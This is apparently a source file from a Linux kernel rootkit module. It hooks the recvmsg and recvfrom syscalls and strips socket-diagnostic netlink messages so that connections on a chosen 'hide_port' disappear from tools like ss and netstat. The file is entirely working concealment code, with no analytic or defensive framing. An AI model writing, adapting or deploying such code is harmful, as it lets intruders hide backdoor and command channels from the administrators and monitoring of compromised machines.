#include <linux/module.h>
#include <linux/socket.h>
#include <linux/net.h>
#include <linux/file.h>
#include <linux/slab.h>
#include <linux/uio.h>
#include <linux/vmalloc.h>
#include <linux/netlink.h>
#include <linux/sock_diag.h>
#include <net/sock.h>
#include <uapi/linux/inet_diag.h>

#include "sys_hooks.h"

asmlinkage long (*orig_recvmsg)(const struct pt_regs *regs);
asmlinkage long (*orig_recvfrom)(const struct pt_regs *regs);

static long filter_nlmsg(char *buf, long n)
{
	struct nlmsghdr *nlh = (struct nlmsghdr *)buf;
	char *out = buf;
	unsigned int rem = (unsigned int)n;
	long new_len = 0;

	while (NLMSG_OK(nlh, rem)) {
		unsigned int msg_sz = NLMSG_ALIGN(nlh->nlmsg_len);
		bool drop = false;

		if (nlh->nlmsg_type == SOCK_DIAG_BY_FAMILY &&
		    nlh->nlmsg_len >= NLMSG_HDRLEN + sizeof(struct inet_diag_msg)) {
			struct inet_diag_msg *r =
				(struct inet_diag_msg *)NLMSG_DATA(nlh);
			if (ntohs(r->id.idiag_sport) == (u16)hide_port ||
			    ntohs(r->id.idiag_dport) == (u16)hide_port)
				drop = true;
		}
		if (!drop) {
			if (out != (char *)nlh)
				memmove(out, nlh, msg_sz);
			out += msg_sz;
			new_len += msg_sz;
		}
		nlh = NLMSG_NEXT(nlh, rem);
	}
	return new_len;
}

static long filter_sock_buf(int fd, char __user *ubuf, long n)
{
	struct file *f;
	struct socket *sock;
	char *kbuf;

	if (n <= 0 || !hide_port)
		return n;
	f = fget(fd);
	if (!f)
		return n;
	sock = sock_from_file(f);
	fput(f);

	if (!sock || !sock->sk ||
	    sock->sk->sk_family != AF_NETLINK ||
	    sock->sk->sk_protocol != NETLINK_SOCK_DIAG)
		return n;

	kbuf = kvmalloc(n, GFP_KERNEL);
	if (!kbuf)
		return n;
	if (copy_from_user(kbuf, ubuf, n)) {
		kvfree(kbuf);
		return n;
	}
	n = filter_nlmsg(kbuf, n);
	if (copy_to_user(ubuf, kbuf, n))
		n = -EFAULT;
	kvfree(kbuf);
	return n;
}

asmlinkage long hooked_recvfrom(const struct pt_regs *regs)
{
	long n = orig_recvfrom(regs);
	return filter_sock_buf((int)regs->di, (char __user *)regs->si, n);
}

asmlinkage long hooked_recvmsg(const struct pt_regs *regs)
{
	int fd = (int)regs->di;
	struct user_msghdr __user *umsg_ptr =
		(struct user_msghdr __user *)regs->si;
	long n;
	struct user_msghdr umsg;
	struct iovec iov;

	n = orig_recvmsg(regs);
	if (n <= 0 || !hide_port)
		return n;
	if (copy_from_user(&umsg, umsg_ptr, sizeof(umsg)))
		return n;
	if (umsg.msg_iovlen < 1)
		return n;
	if (copy_from_user(&iov, umsg.msg_iov, sizeof(iov)))
		return n;
	if ((size_t)n > iov.iov_len)
		return n;
	return filter_sock_buf(fd, iov.iov_base, n);
}
